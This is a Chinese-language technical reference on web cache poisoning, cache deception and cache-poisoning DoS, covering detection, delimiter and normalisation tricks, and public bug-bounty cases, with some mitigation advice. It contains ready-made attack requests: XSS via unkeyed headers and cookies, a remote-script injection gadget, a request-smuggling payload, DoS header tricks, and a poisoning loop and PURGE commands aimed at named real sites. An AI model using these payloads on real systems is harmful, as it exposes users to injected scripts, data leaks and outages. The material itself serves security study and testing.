---
attack_surface:
  - 缓存/代理逻辑
  - 协议解析差异
  - 配置缺陷
impact:
  - 身份伪造
  - 完整性破坏
  - 可用性破坏
  - 信息泄露
risk_level: 高
---

# Web Cache Poisoning & Cache Deception — 缓存投毒与缓存欺骗

> 关联文档：[Special HTTP Headers](../../Web%20Servers%20%26%20Middleware/Special%20HTTP%20Headers/README.md) · [HTTP Request Smuggling](../HTTP%20Request%20Smuggling/README.md) · [Abusing Hop-by-Hop Headers](../Abusing%20hop-by-hop%20headers/README.md) · [Open Redirect](../../User%20input/Reflected%20Values/Open%20Redirect/README.md) · [Client Side Path Traversal](../../User%20input/Reflected%20Values/Client%20Side%20Path%20Traversal/README.md) · [URL 路径解析差异](./URL%20路径解析差异.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Web 缓存投毒（cache poisoning）是让共享缓存存入一段恶意响应，再把它返回给其他用户；Web 缓存欺骗（cache deception）是让缓存存入其他用户的敏感响应，攻击者随后把这份响应取回。缓存投毒的链条是「找到能改变响应却不在缓存键里的输入 → 利用它构造有害响应 → 确保该响应被写入缓存 → 其他用户命中同一缓存键」，缓存欺骗的链条是「用路径/扩展名让缓存判定为可缓存 → 源站把敏感内容写进同一响应 → 攻击者按同一键匿名取回」。本文核心名词：缓存键（cache key，缓存用来区分不同响应的输入集合）、非键输入（unkeyed input，不参与缓存键却影响响应的字段）、缓存欺骗（cache deception）、CPDoS（cache-poisoning denial of service，把缓存投毒用于拒绝服务）。

## 1.1 攻击面

| 攻击面 | 说明 |
|--------|------|
| 缓存/代理逻辑 | 缓存键由方法、Host、路径、部分查询参数构成；未进入键的输入（头、cookie、编码差异）仍可改变响应 |
| 协议解析差异 | 缓存与源站对分隔符、URL 编码、点段、Host 大小写的规范化结果不一致，同一 URL 在两层被判成不同资源 |
| 配置缺陷 | 按扩展名/静态目录缓存、缓存错误响应、信任方法覆盖头、暴露 `PURGE`、未声明 `Vary`、依赖 UA 黑名单等 |

两类攻击都建立在**客户端 → 缓存层（CDN/反向代理）→ 源站**三方对同一请求的认知不一致之上：缓存投毒利用的是「谁写入、写给谁」，缓存欺骗利用的是「谁的响应被写进公共键」。

## 1.2 分类依据

| 类别 | 判定依据 | 本文位置 |
|------|----------|----------|
| 基础投毒手法 | 非键输入改变响应 + 响应可缓存 | 0x03 |
| 分隔符/规范化/静态资源差异 | 缓存与源站对 URL 的可缓存性、路由判定不同 | 0x04 |
| CPDoS | 让源站产生错误/空体/坏重定向，缓存仍存 | 0x05 |
| 真实案例 | 公开事件中的具体向量与影响 | 0x06 |
| 产品级实现缺陷 | 代理/CDN/框架自身的逻辑缺陷 | 0x07 |
| 缓存欺骗 | 敏感响应被写进公共缓存键 | 0x08 |

## 1.3 缓存投毒与缓存欺骗的区别

> **Web 缓存投毒与 Web 缓存欺骗有什么区别？**
>
> - **Web 缓存投毒**：攻击者使应用在缓存中存储**恶意内容**，该内容从缓存提供给其他用户。
> - **Web 缓存欺骗**：攻击者使应用在缓存中存储**属于其他用户的敏感内容**，攻击者随后从缓存取回该内容。

判定轴是「谁写入、谁受害」：投毒把攻击者构造的响应推给其他用户；欺骗把其他用户的响应交给攻击者。

## 1.4 两类攻击的步骤拆解

缓存投毒：

1. **发送含非键输入的请求**：例如携带 `X-Forwarded-Host: evil.com`，该头不参与缓存键却影响响应。
2. **源站产生有害响应**：源站信任该输入并把它反射进响应体。
3. **缓存按键存入**：缓存以 `Method + Host + Path`（外加被键控的查询参数）为键，把有害响应写进公共缓存桶。
4. **受害者命中**：普通用户请求同一缓存键 → 缓存命中 → 收到有害响应。

缓存欺骗：

1. **构造特殊路径**：如 `https://target.com/api/user/settings/avatar.jpg`，诱导受害者访问。
2. **两层认知偏差**：缓存层见 `.jpg` 后缀判为静态资源并缓存；源站忽略不存在的后缀，返回 `/api/user/settings` 的实际内容。
3. **响应入缓存**：CDN 把受害者的私密 JSON 当作「图片」写入缓存。
4. **攻击者取回**：攻击者访问同一路径，从缓存拿到受害者的私密数据。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 缓存命中头

响应被存入缓存时通常有头提示。需要重点关注的头见 [HTTP 缓存头清单](../../Web%20Servers%20%26%20Middleware/Special%20HTTP%20Headers/README.md)（`X-Cache`、`Cache-Control`、`Vary`、`Age` 等）。

| 头 | 含义 |
|----|------|
| `X-Cache: miss` / `hit` | 本次是否命中缓存 |
| `Cache-Control: public, max-age=1800` | 可被共享缓存、有效期 1800 秒 |
| `Vary` | 额外被当作缓存键一部分的头（即使平时是非键头） |
| `Age` | 对象已在代理缓存中存在的秒数 |
| `CF-Cache-Status: HIT` / `MISS` | Cloudflare 缓存命中 / 未命中 |
| `Server-Timing: cdn-cache; desc=HIT` | CDN 侧缓存命中 |
| `Server: cloudflare` / `Via: varnish` | 缓存架构指纹（Cloudflare / Varnish） |

`Vary: User-Agent` 意味着若已知受害者 UA，可用该 UA 投毒，让使用同一 UA 的用户命中。[2]

### 2.1.2 缓存错误码探测

怀疑响应被缓存时，可先发送一个**带坏头**的请求，它应触发 **400**；随后正常请求同一资源，若仍返回 **400**，说明错误响应已被缓存（甚至可直接用于 DoS）。

> 注意：有时这类状态码不会被缓存，因此该测试**并不可靠**。更多 DoS 方向见 [0x05 缓存投毒致 DoS](#0x05-缓存投毒致-doscpdos)。

### 2.1.3 识别与评估非键输入

用 [Param Miner](https://portswigger.net/bappstore/17d2949a985c4b7ca092728dba871943) **暴力枚举可能改变响应**的参数与头。例如某页面用 `X-Forwarded-For` 决定加载脚本的地址：

```html
<script type="text/javascript" src="//<X-Forwarded-For_value>/resources/js/tracking.js"></script>
```

> 测试时给每个请求加唯一的缓存破坏参数，避免把测试响应缓存给真实用户；Param Miner 可自动加 cache buster。[1]

### 2.1.4 确认响应被缓存

识别出可被滥用的页面、参数或头与利用方式后，需要让该页面进入缓存；取决于资源类型，可能需要持续尝试数秒。`X-Cache` 可直观区分 `miss`（未缓存）与 `hit`（已缓存）。

投毒时要**谨慎选择使用的头**：某些头可能出乎意料地参与键控，导致受害者必须携带同款头才会命中。务必**用不同浏览器复测**投毒是否生效。[1]

## 2.2 前置条件与限制

- 影响主要取决于**能成功缓存什么响应**与**受影响页面的流量**；缓存条目的寿命不必然限制影响——攻击可脚本化地反复投毒。[1]
- 错误状态码不一定被缓存，2.1.2 的探测可能漏报。
- `Vary` 只覆盖它列出的维度；未列出的头仍可能是非键输入。
- 缓存键的判定需要实测：改变某个输入后观察是否 `miss`→`hit`，以及受害端是否命中同一键。

## 2.3 验证思路

低爆炸半径的验证顺序是：先取**基线**，再发**投毒请求**，最后不带恶意输入做**验证请求**；对比状态码、响应体长度与缓存头（`X-Cache`、`CF-Cache-Status`、`Cache-Status`、`Age`）。具体命令见 [5.2 快速验证流程](#52-快速验证流程)。

## 2.4 识别缓存键与非键输入的具体步骤

用 [Param Miner](https://portswigger.net/bappstore/17d2949a985c4b7ca092728dba871943) 自动枚举，再手工确认。

**识别缓存键**：

- **参数探测法**：改变某个查询参数（如 `?cb=123`），若响应先 `miss`、同值再请求变 `hit`，说明该参数参与缓存键。
- **分块解析测试**：测试 `;` 或 `?` 是否导致缓存与后端对路径/参数的解析不一致（见 [3.7 Parameter Cloaking](#37-parameter-cloaking)）。

**识别非键输入**：寻找能改变页面内容却不改变缓存键的隐藏变量：

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
```

若响应中出现 `evil.com`（反射成功）且仍为 `X-Cache: hit`（键未改变），即找到一个非键输入。

**常见非键输入**：`X-Forwarded-Host`、`X-Forwarded-Scheme`、`X-HTTP-Method-Override`、`Content-Type`、`User-Agent`。

---

# 0x03 基础投毒手法

## 3.1 反射头注入 → 缓存 XSS（Easiest example）

类似 `X-Forwarded-For` 的头被未过滤地反射到响应中时，可发送基础 XSS payload 并投毒缓存，让所有访问该页面的用户触发 XSS：[2]

```html
GET /en?region=uk HTTP/1.1
Host: innocent-website.com
X-Forwarded-Host: a."><script>alert(1)</script>"
```

> 注：原文正文提到的是 `X-Forwarded-For`，示例实际使用 `X-Forwarded-Host`，两者都是常见可反射头；payload 保持原样。
>
> 该操作投毒的是 `/en?region=uk`，而**不是** `/en`。[2]

## 3.2 构造有害响应

确定参数/头之后，检查它如何被**清洗**、**反射位置**以及如何影响响应，再判断能否加以滥用：执行 XSS、加载攻击者控制的 JS，或制造 DoS。[1]

## 3.3 Cookie 反射与类型转换

Cookie 值也可能被反射到响应中。若可借此造成 XSS，则加载该缓存响应的多个客户端都会中招：[2]

```html
GET / HTTP/1.1
Host: vulnerable.com
Cookie: session=VftzO7ZtiBj5zNLRAuFpXpSQLjS4lBmU; fehost=asd"%2balert(1)%2b"
```

该 payload 示例出自 PortSwigger 实验「Web cache poisoning with an unkeyed cookie」[23]。

> 若该脆弱 cookie 被大量用户使用，正常请求会不断冲刷缓存。[2]

### 3.3.1 类型转换校验 + 原始 Cookie 反射（Discourse）

把 cookie 转成整数的查询可能接受一个渲染时不安全的值：Discourse 案例中，以合法配色 ID 开头的字符串通过了数据库查询，但**原始字符串**随后被插入 HTML 属性。其匿名页缓存键包含**请求路径、`Accept` 头、URL scheme、host 与 `User-Agent`**，却**遗漏了 `color_scheme_id`**，于是一个匿名响应可把注入标记带给同一缓存桶的其他访客。[20]

用唯一的无害探针 URL、两次请求使用相同 `User-Agent` 来测试该错配：第一次携带 `color_scheme_id=2"><b data-cache-probe=1>`（使用目标上真实存在的 ID）；第二次不带该 cookie 请求完全相同的 URL。第二次响应出现标记即同时确认 HTML 注入与缺失的缓存键维度。成功注入标记后，在严格 CSP 下仍需合适的脚本 gadget；见 [CSP Bypass](../../User%20input/HTTP%20Headers/CSP%20Bypass/README.md) 中的 trusted-loader selector hijacking。[20] 该案例的实际 gadget 是 Discourse 启动脚本里的 `link[rel=modulepreload][data-plugin-name]` 选择器：注入 `<link rel="modulepreload" data-plugin-name="poc" href="https://example.com/xss.js">` 后，受信脚本会 `import()` 该 href；攻击者服务器需返回 `Access-Control-Allow-Origin` 才能成功。该问题已于 **2026-07-28** 修复（**CVE-2026-55674**），修复为对颜色方案 cookie 做严格整数校验并将其加入匿名缓存键。[20]

## 3.4 多头组合

有时需要**同时利用多个非键输入**。例如把 `X-Forwarded-Host` 设为自己控制的域名、把 `X-Forwarded-Scheme` 设为任意非 `HTTPS` 值；当服务器强制 HTTPS 并用 `X-Forwarded-Host` 作为重定向目标域名时，就能得到开放重定向：[7][22]

```html
GET /resources/js/tracking.js HTTP/1.1
Host: acc11fe01f16f89c80556c2b0056002e.web-security-academy.net
X-Forwarded-Host: ac8e1f8f1fb1f8cb80586c1d01d500d3.web-security-academy.net/
X-Forwarded-Scheme: http
```

[7] 的 Zendesk 案例是只伪造 `X-Forwarded-Scheme` 造成 301 循环，可与本节的 host+scheme 组合区分。

## 3.5 受限 `Vary`

若发现 `X-Host` 被用作加载 JS 资源的域名，但响应的 `Vary` 头声明的是 `User-Agent`，则需要先设法获取受害者的 User-Agent，再用该 UA 投毒：[2]

```html
GET / HTTP/1.1
Host: vulnerable.net
User-Agent: THE SPECIAL USER-AGENT OF THE VICTIM
X-Host: attacker.com
```

## 3.6 Fat GET

发送一个 GET 请求，参数同时出现在 URL 与请求体中。若源站使用请求体里的参数、而缓存服务器按 URL 缓存，则访问该 URL 的任何人实际会用到请求体中的参数。类似 James Kettle 在 GitHub 上发现的漏洞：

```http
GET /contact/report-abuse?report=albinowax HTTP/1.1
Host: github.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 22

report=innocent-victim
```

可在 PortSwigger 的 **Web cache poisoning via a fat GET request** 靶场练习。[18]

## 3.7 Parameter Cloaking

例如在 Ruby 服务中可用 **`;`** 而非 **`&`** 分隔参数，从而把非键参数的值藏进键控参数里并加以滥用。可在 PortSwigger 的 **Web cache poisoning via parameter cloaking** 靶场练习。[19]

```http
GET /js/geolocate.js?callback=setCountryCookie&utm_content=foo;callback=alert(1) HTTP/1.1
Host: vulnerable.net
```

说明：缓存键只保留 `callback=setCountryCookie`（`X-Cache-Key: /js/geolocate.js?callback=setCountryCookie`），而 `utm_content` 后用 `;` 追加的第二个 `callback` 不进入键，却覆盖了响应中的回调函数。[19]

两层解析对比如下：

| 层 | 解析 | 结果 |
|----|------|------|
| 缓存 | `utm_content` 不参与键控，忽略其中的 `;callback=...` | 缓存键 = `callback=setCountryCookie` |
| 源站（Ruby） | `;` 视作分隔符，`callback` 出现两次取最后一个 | 响应使用 `callback=alert(1)` |

## 3.8 借助 HTTP 请求走私投毒

将恶意响应「对接」到正常用户缓存键上的方法，见 [HTTP Request Smuggling](../HTTP%20Request%20Smuggling/README.md) 中关于利用 HTTP 请求走私执行缓存投毒的小节。

一个把后续响应错位到公共缓存键的 CL.TE 示例：

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
Content-Length: 124
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: attacker.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

上例为 CL.TE 载荷：被走私的 `GET /post/next?postId=3` 会经站内重定向跳到 `/post?postId=4`，且重定向域名取自 `Host` 头——把 `Host` 设为攻击者域名即构成「站内重定向到开放重定向」，其 302 指向攻击者脚本。该 302 写入 `/static/include.js` 的缓存键后，后续对该脚本的请求都会拿到攻击者脚本。

---

# 0x04 分隔符、规范化与静态资源差异

## 4.1 机制

> 目标是让缓存把请求判定为**可缓存**，同时让源站把同一 URL 路由到**动态端点**。如果缓存键保留了一个后缀或规范化路径，而源站将其丢弃，攻击者就能在可复用的键下存入个性化响应、XSS/重定向响应，或对攻击者控制 JS 的引用。

本节是 PortSwigger「Gotta cache 'em all」中所述技术的摘要，用于利用缓存代理与 Web 服务器之间的差异。[U1]

## 4.2 分隔符（Delimiters）

URL 分隔符因框架/服务器而异，会影响路由与响应处理。[U1] 常见源站分隔符：

- **分号**：Spring 用于矩阵变量（如 `/hello;var=a/world;var1=b;var2=c` → `/hello/world`）。
- **点号**：Ruby on Rails 可据此选择响应格式（如 `/MyAccount.css` 可能路由到 `/MyAccount` 的 CSS 格式）。
- **空字节**：在 OpenLiteSpeed 中截断路径（如 `/MyAccount%00aaa` → `/MyAccount`）。
- **换行字节**：在 Nginx 中分隔 URL 组件（如 `/users/MyAccount%0aaaa` → `/account/MyAccount`）。

发现其他分隔符的三步法：

1. **Step 1**：找出不可缓存的请求，用它们监测带候选分隔符的 URL 如何处理。
2. **Step 2**：在路径后追加随机后缀，比较服务器响应，判断某字符是否充当分隔符。
3. **Step 3**：在随机后缀前插入候选分隔符，观察响应是否变化，以确认分隔符生效。[U1]

> 检测时要把**未编码与 URL 编码**两种形式都试一遍；可以先用 Burp Intruder 对全部 ASCII 字符做字典跑一遍。除源站分隔符外，还要单独探测**缓存分隔符**：对一个已确认命中缓存的静态请求，在路径后追加 `<候选分隔符><随机值>`，若响应与基线完全相同，说明缓存把该字符当分隔符（缓存通常只把 `?` 当分隔符）。[U1]
>
> Nginx 的 `%0a` 分隔仅在配置了路径重写、且重写规则映射前缀而非整条路径时成立，例如 `rewrite /user/(.*) /account/$1 break;`。[U1]

## 4.3 规范化与编码

- **目的**：缓存与源站的 URL 解析器都会规范化 URL，以提取用于端点映射与缓存键的路径。
- **过程**：识别路径分隔符，解码字符、移除点段后归一化路径。

### 4.3.1 编码（Encodings）

Nginx、Node、CloudFront 等服务器/代理对分隔符的解码不同，导致 CDN 与源站不一致。例如源站把 `/myAccount%3Fparam` 转为 `/myAccount?param`，而缓存服务器仍以 `/myAccount%3Fparam` 作为键，就产生了不一致。[U1]

检测方法：先加载未编码的路径，再对其中不同字符做 URL 编码后发送，观察编码路径的响应是否来自缓存。[U1]

### 4.3.2 点段（Dot segment）

点段规范化是另一处差异来源。对 `/static/../home/index` 或 `/aaa..\home/index`，一方可能按字面路径建键，另一方却解析点段或反斜杠。对比带缓存破坏参数的基线与规范化/非规范化变体；由于成功的缓存欺骗探针可能**公开**某响应，只能使用非敏感的测试账号。[U1]

## 4.4 静态资源判定

许多缓存用默认或自定义规则把看似静态的资源判为可缓存。[U1] 常见分类依据：

- **扩展名**：Cloudflare 默认把一份文档化的扩展名列表视为可缓存，并不单纯因 MIME 类型缓存 HTML/JSON。实际是否存储仍取决于方法、响应码、`cache-control`、大小、套餐与缓存规则；「按扩展名可缓存」不等于「一定被缓存」。[U2] 当前默认列表包括：`7z, csv, gif, midi, png, tif, zip, avi, doc, gz, mkv, ppt, tiff, zst, avif, docx, ico, mp3, pptx, ttf, apk, dmg, iso, mp4, ps, webm, bin, ejs, jar, ogg, rar, webp, bmp, eot, jpg, otf, svg, woff, bz2, eps, jpeg, pdf, svgz, woff2, class, exe, js, pict, swf, xls, css, flac, mid, pls, tar, and xlsx`。
  - 分隔符叠加静态扩展名可存入动态响应：缓存键为 `/home$image.png`，而源站把 `$image.png` 视为分隔符/后缀并路由到 `/home`。
- **知名静态目录**：自定义规则常把 `/static`、`/assets`、`/wp-content`、`/media`、`/templates`、`/public`、`/shared` 等判为静态，但这些是约定而非通用行为。
  - 分隔符 + 静态目录 + 编码穿越可制造同一错配；例如一方把 `/home/..%2fstatic/something` 按 `/static/something` 建键，而源站返回 `/home`。
  - **静态目录 + 点段**：请求 `/static/..%2Fhome` 或 `/static/..%5Chome` 可能被原样缓存，但响应来自 `/home`。
- **静态文件**：规则可能特判 `/robots.txt`、`/favicon.ico`、`/index.html`。因此 `/home/..%2Frobots.txt` 可能按 `/robots.txt` 建键，而源站返回 `/home`。[U1]

> 两个方向要分开测：**前端先规范化**的 CDN（默认 Amazon CloudFront、Microsoft Azure、Imperva）会先解析 `/home/..%2fstatic/x` 再套静态目录规则；**前端不规范化**的 CDN（默认 Cloudflare、Google Cloud、Fastly）不解析点段。若源站会在映射端点前规范化（如 Nginx、Microsoft IIS、OpenLiteSpeed），就能利用不规范化点段的 CDN 命中静态目录规则；IIS 与不转换反斜杠的缓存组合时，编码反斜杠会被缓存当成斜杠。
>
> 点段必须编码（如 `..%2f`），否则受害者浏览器会先解析掉它，原始恶意路径不会被发出。[U1]

## 4.5 条件与失败场景

- 必须同时满足：缓存判为可缓存、源站路由到动态端点，且缓存键保留了源站会丢弃的后缀或规范化路径。
- 「可缓存」受方法、响应码、缓存控制、大小、套餐与规则共同影响，单靠扩展名不保证被存。
- 探针可能公开响应，测试只用非敏感账号，并尽量加缓存破坏参数隔离。

## 4.6 键规范化与前后端分隔符投毒（补充自 [U1]）

- **键规范化**：若 CDN 在生成缓存键前解析点段/编码（Azure、Imperva 默认如此），可用 `/<后端路径>/..%2f<投毒路径>` 把恶意响应写到高频路径（如 `/home`）的键下。前提是源站对特殊映射不规范化，或路径本身会被反射。
- **后端分隔符**：源站把某字符当分隔符、缓存不当，则可构造 `/<后端路径><分隔符><点段><投毒路径>`，让缓存键以投毒路径结尾。
- **前端分隔符**：缓存把某字符（如 `#`/fragment）当分隔符且会规范化键时，可用于 Web Cache Poisoning（无需用户交互，因此可以用浏览器不会发送的字符）。示例：Azure 把 `#` 当分隔符且规范化路径。
- **Cache-What-Where**：把本身不可利用的开放重定向/自反射 XSS 与上述键混淆组合，投毒 `/main.js` 等高频资源；若开放重定向本身带 `Cache-Control: public`，甚至不需要静态扩展名。
- **防御（[U1] 原文）**：不要规范化缓存键；不要把分隔符后的后缀转发给源站；确保 `Cache-Control: no-store/private` 的优先级高于缓存规则，否则禁用规则或换用解析一致的 CDN/源站。

---

# 0x05 缓存投毒致 DoS（CPDoS）

## 5.1 机制

> 这些技术试图让**源站**对某请求返回**错误、空白响应体或损坏的重定向**，而**缓存仍视其为有效/可缓存**。一旦存入，被投毒对象会让所有命中同一缓存键的用户无法访问。

> 验证时用**尽可能小的爆炸半径**：先发基线，再发投毒，最后发不带恶意输入的验证请求；对比状态码、响应体长度与 `X-Cache`、`CF-Cache-Status`、`Cache-Status`、`Age` 等缓存头。PortSwigger 的具体建议是用唯一的缓存破坏参数（如 `?dontpoisoneveryone=1`）证明投毒，而不实际打垮站点。[D2]

若问题依赖**路径混淆**、**静态扩展名/目录**或其他 URL 解析器差异，先看 [0x04 分隔符、规范化与静态资源差异](#0x04-分隔符规范化与静态资源差异)。

## 5.2 快速验证流程

```bash
url='https://target.tld/app.js'

# 1) Baseline
curl -isk "$url" | egrep -i '^(HTTP/|x-cache:|cf-cache-status:|cache-status:|age:|content-length:)'

# 2) Poison attempt
curl -isk -H 'X-HTTP-Method-Override: HEAD' "$url" | egrep -i '^(HTTP/|x-cache:|cf-cache-status:|cache-status:|age:|content-length:)'

# 3) Validation
curl -isk "$url" | egrep -i '^(HTTP/|x-cache:|cf-cache-status:|cache-status:|age:|content-length:)'
```

## 5.3 常见 CPDoS 原语

### 5.3.1 HTTP Header Oversize（HHO）

发送一个**缓存接受、源站拒绝**的超大头部。若结果 4xx 被缓存，后续正常请求就会拿到缓存的错误页：

```http
GET / HTTP/1.1
Host: redacted.com
X-Oversized-Header: Big-Value-00000000000000000000000000000000000000000000000000
```

当 **CDN/头大小上限大于源站/框架上限**时尤其有效。[D1]

具体限额示例：**Apache HTTPD 约 8,192 字节**，**Amazon CloudFront 最高 20,480 字节**；可以用**大量小头**，也可以用**单个超大的头名/头值**来构造。[D1]

### 5.3.2 HTTP Meta Character（HMC）与意外值

发送 **`\0`**、**`\b`**、**`\r`**、**`\n`** 等控制/元字符，或缓存会转发而源站拒绝的畸形值；某些源站也会在语法合法但意外的值（如伪造的 `Content-Type`）上报错：

```http
GET / HTTP/1.1
Host: redacted.com
X-Metachar-Header: \0
```

```http
GET /anas/repos HTTP/2
Host: redacted.com
Content-Type: HelloWorld
```

配置不当的解析器还可能因 `\:` 之类的值失败。[D1]

HMC 成立需要两个条件同时满足：

1. **该头不参与缓存键**：异常头不改变缓存键，有害响应才会写入所有人共用的键位，而不只是攻击者独有的键位。
2. **容忍度不对称**：缓存能接受（转发）该值、源站却拒绝。同一控制字符，CDN 的宽松解析器放行，源站的严格解析器返回错误。

仅满足其一都不构成 HMC：只有非键控才能污染公共缓存桶，只有容忍度不对称才能让异常响应被生成并存回该桶。

### 5.3.3 触发错误的非键头

某些后端见到特定头就返回错误/拒绝页，但缓存键并不随该头变化：

```http
GET /app.js HTTP/2
Host: redacted.com
X-Amz-Website-Location-Redirect: someThing

HTTP/2 403 Forbidden
X-Cache: hit

Invalid Header
```

当 `Forwarded`、`X-Forwarded-Host`、`X-Forwarded-Port` 及特定应用的路由头影响重定向或源站路由时，也应测试。[D2]

### 5.3.4 HTTP 方法覆盖攻击（HMO）

若应用或中间件支持 `X-HTTP-Method-Override`、`X-HTTP-Method`、`X-Method-Override` 等方法覆盖头，可把普通 `GET` 在源站变成不支持或无响应体的方法，而缓存仍按 `GET` 键存储响应：

```http
GET /app.js HTTP/1.1
Host: redacted.com
X-HTTP-Method-Override: HEAD
```

值得测试 `HEAD`、`TRACE`、`PUT`、`DELETE`、`POST`。`HEAD` 尤其危险：部分技术栈返回 `200 OK` 且 `Content-Length: 0`，相当于为所有人清空该资源。[D1]

### 5.3.5 Unkeyed Port

若 `Host` 头中的端口被反射到响应、却被排除在缓存键之外，就可能把重定向投毒到未使用的端口：[D2]

```http
GET /index.html HTTP/1.1
Host: redacted.com:1

HTTP/1.1 301 Moved Permanently
Location: https://redacted.com:1/en/index.html
X-Cache: miss
```

### 5.3.6 Long Redirect DoS

若非键参数被复制进重定向目标，可让缓存存下一个后续解析为 `414 URI Too Large`、`431 Request Header Fields Too Large` 或其他错误的重定向：

```http
GET /login?x=veryLongUrl HTTP/1.1
Host: www.cloudflare.com

HTTP/1.1 301 Moved Permanently
Location: /login/?x=veryLongUrl
CF-Cache-Status: HIT

GET /login/?x=veryLongUrl HTTP/1.1
Host: www.cloudflare.com

HTTP/1.1 414 Request-URI Too Large
CF-Cache-Status: MISS
```

## 5.4 归一化、路径与 Fat GET

### 5.4.1 Host 头大小写归一化

`Host` 头不区分大小写，但某些源站或路由层仍会因大小写产生不同行为。若缓存为键归一化 Host、而源站使用原始值，混合大小写的 `Host` 就能投毒规范缓存桶：

```http
GET /img.png HTTP/1.1
Host: Cdn.redacted.com

HTTP/1.1 404 Not Found
X-Cache: miss

Not Found
```

### 5.4.2 路径规范化 / 静态规则混淆

某些缓存的路径规范化或分类与源站不同：一个对前端看似可缓存的路径（`/assets/...`、`.css`、`.js`、点段、编码点、分隔符）可能映射到源站会返回错误或空响应的动态路由。若静态外观的键被缓存，该动态端点就通过这个缓存键变得不可用：

```http
GET /api/v1%2e1/user HTTP/1.1
Host: redacted.com

HTTP/1.1 404 Not Found
X-Cache: miss

Not Found
```

分隔符/静态扩展名/静态目录技巧见 [0x04 分隔符、规范化与静态资源差异](#0x04-分隔符规范化与静态资源差异)。

### 5.4.3 Fat GET（DoS 视角）

某些缓存/源站拒绝带请求体的 `GET`，或源站从请求体读取参数而缓存只按 URL 建键，因此可在干净的 `GET` 缓存键下存入错误或异常响应：

```http
GET /index.html HTTP/2
Host: redacted.com
Content-Length: 3

xyz

HTTP/2 403 Forbidden
X-Cache: hit
```

> 这与 [3.6 Fat GET](#36-fat-get) 是同一原语，此处从「制造可缓存错误响应」的 DoS 角度给出另一个示例。

## 5.5 框架 / 内部缓存投毒

近期框架漏洞表明，**CPDoS 不限于 CDN 层的经典 4xx/5xx 缓存投毒**，框架内部缓存或上游 CDN 也可能存入：

- 本应正常填充的静态/ISR 页面却返回 **`204 No Content`**；
- **`200 OK`** 且 **`Content-Length: 0`** 的响应；
- 本应保持 **`private, no-store`** 却被强制变成 **`s-maxage`** / **`stale-while-revalidate`** 的响应。

实践中，一次精心构造的请求就能清空 HTML 页面或 JS 资源，无需传统错误页。测试现代框架时，对比同一端点带/不带框架特定缓存/数据头，观察 `Cache-Control`、响应体长度与共享缓存头的变化。评估 Next.js 目标时，参见其框架缓存投毒公告。[D3]

以 Next.js 为例，**CVE-2025-49826** 影响 `>= 15.0.4-canary.51, < 15.1.8`，**15.1.8** 修复；问题是在特定条件下把 **204** 响应缓存给静态页面。[D3]

---

# 0x06 真实案例研究

以下前 8 个案例源自同一篇二次整理，逐案给出机制、payload 与验证要点。[15] 后续案例来自其他一手/二手 writeup。

| 案例 | 时间 / 报告号 | 赏金 | 报告人 / 备注 | 一手来源 |
|---|---|---|---|---|
| 6.1 HackerOne XFH | 2014，HackerOne #487 | 未披露 | [15]；原文未提 canonical URL | [HackerOne #487](https://hackerone.com/reports/487) |
| 6.2 GitHub Content-Type | GitHub | **$7,500**（youst.in；herish 误写 $4,850） | Iustin Ladunca | [Cache Poisoning at Scale](https://youst.in/research/cache-poisoning-at-scale/)（[5]） |
| 6.3 Shopify 多主机 | Report #977851 | **$6,300**（初始 $1,300） | Iustin Ladunca | [HackerOne #977851](https://hackerone.com/reports/977851) |
| 6.4 私有项目 JS 301 | 21 个子域 | **$3,000** | Critical | 二手汇编（[15]），原报告号未给出 |
| 6.5 GitLab GCS | Report #1160407 | **$4,850**（youst.in；herish 未写） | Iustin Ladunca | [HackerOne #1160407](https://hackerone.com/reports/1160407) |
| 6.6 HackerOne 静态资源 | HackerOne | **$2,500** | DoS 当时不在范围但获奖 | 二手汇编（[15]），原报告号未给出 |
| 6.7 Cloudflare Host 大小写 | 20+ 项目 | **$500–$3,000/项目** | Iustin Ladunca；Fastly/Cloudflare 已修复 | 二手汇编（[15]），原报告号未给出 |
| 6.8 Red Hat OG | Red Hat | — | James Kettle (PortSwigger) | [Practical Web Cache Poisoning](https://portswigger.net/research/practical-web-cache-poisoning)（[24]） |

> 6.9–6.11 的一手来源见对应小节标题下的「来源」行。

## 6.1 HackerOne 全局重定向（`X-Forwarded-Host`）

**来源**：[HackerOne report #487 — DNS Cache Poisoning](https://hackerone.com/reports/487)

> 注：报告标题作 DNS Cache Poisoning，正文机制为 XFH 缓存投毒。

源站用 `X-Forwarded-Host` 决定重定向目标；由于缓存键只用 `Host` 头，一个响应即可毒害所有访问 `/` 的访客。投毒：

```http
GET / HTTP/1.1
Host: hackerone.com
X-Forwarded-Host: evil.com
```

立即不带伪造头重新请求 `/`；若重定向持续，就获得了全局 Host 伪造原语，常可把反射型重定向/Open Graph 链接升级为存储型问题。[15][25]

## 6.2 GitHub 仓库 DoS（`Content-Type` + `PURGE`）

**来源**：[Cache Poisoning at Scale](https://youst.in/research/cache-poisoning-at-scale/)（[5]）

匿名流量只按路径建键，而后端在遇到意外 `Content-Type` 时进入错误状态；该错误响应对仓库所有未认证用户都可缓存。GitHub 还（意外地）遵从 `PURGE` 动词，使攻击者能清除健康条目、按需强制缓存拉取被投毒变体：

```bash
curl -H "Content-Type: invalid-value" https://github.com/user/repo
curl -X PURGE https://github.com/user/repo
```

应始终对比认证与匿名缓存键，模糊测试如 `Content-Type` 这类少被键控的头，并探测暴露的缓存维护动词以自动化重复投毒。[15][5]

## 6.3 Shopify 跨主机持久化循环

**来源**：[HackerOne report #977851 — Shopify cache poisoning](https://hackerone.com/reports/977851)

多层缓存有时需要多次相同命中才提交新对象。Shopify 在多个本地化主机间复用同一缓存，因此持久化意味着影响大量属性。可用短循环反复播种：

```python
import requests, time
for i in range(100):
    requests.get("https://shop.shopify.com/endpoint",
                 headers={"X-Forwarded-Host": "attacker.com"})
    time.sleep(0.1)
print("attacker.com" in requests.get("https://shop.shopify.com/endpoint").text)
```

在得到 `hit` 后，爬取共享同一缓存命名空间的其他主机/资源，以证明跨域爆炸半径。[15][26]

## 6.4 JS 资产重定向 → 存储型 XSS 链

**来源**：二手汇编（[15]），原报告号未给出。

